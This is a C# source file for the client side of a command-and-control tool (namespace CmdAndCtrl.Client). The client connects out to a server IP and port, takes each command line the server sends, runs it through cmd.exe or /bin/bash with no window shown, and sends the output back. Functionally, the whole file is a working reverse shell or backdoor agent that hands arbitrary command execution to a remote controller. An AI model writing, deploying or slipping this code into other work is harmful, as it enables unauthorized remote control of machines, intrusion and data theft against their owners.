using System.Diagnostics;
using System.Net.Sockets;
using System.Text;

namespace CmdAndCtrl.Client;

public class Client
{
    private readonly string _ip;
    private readonly int _port;

    public Client(string ip, int port)
    {
        _ip = ip;
        _port = port;
    }

    public async Task StartAsync()
    {
        try
        {
            using TcpClient client = new TcpClient();
            await client.ConnectAsync(_ip, _port);
            Console.WriteLine($"Connected to server at {_ip}:{_port}");

            using NetworkStream stream = client.GetStream();
            StreamReader reader = new StreamReader(stream, Encoding.UTF8);
            StreamWriter writer = new StreamWriter(stream, Encoding.UTF8) { AutoFlush = true };

            while (client.Connected)
            {
                string? command = await reader.ReadLineAsync();
                if (command == null) break;

                Console.WriteLine($"Received command: {command}");
                string result = ExecuteCommand(command);

                await writer.WriteLineAsync("START_RESPONSE");
                await writer.WriteLineAsync(result);
                await writer.WriteLineAsync("END_RESPONSE");
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"Error: {ex.Message}");
        }
    }

    private string ExecuteCommand(string command)
    {
        try
        {
            string fileName = "cmd.exe";
            string arguments = $"/c {command}";

            if (!OperatingSystem.IsWindows())
            {
                fileName = "/bin/bash";
                arguments = $"-c \"{command}\"";
            }

            ProcessStartInfo psi = new ProcessStartInfo
            {
                FileName = fileName,
                Arguments = arguments,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
                CreateNoWindow = true
            };

            using Process? process = Process.Start(psi);
            if (process == null) return "Failed to start process.";

            string output = process.StandardOutput.ReadToEnd();
            string error = process.StandardError.ReadToEnd();
            process.WaitForExit();

            return string.IsNullOrEmpty(error) ? output : $"{output}\nError:\n{error}";
        }
        catch (Exception ex)
        {
            return $"Exception: {ex.Message}";
        }
    }
}
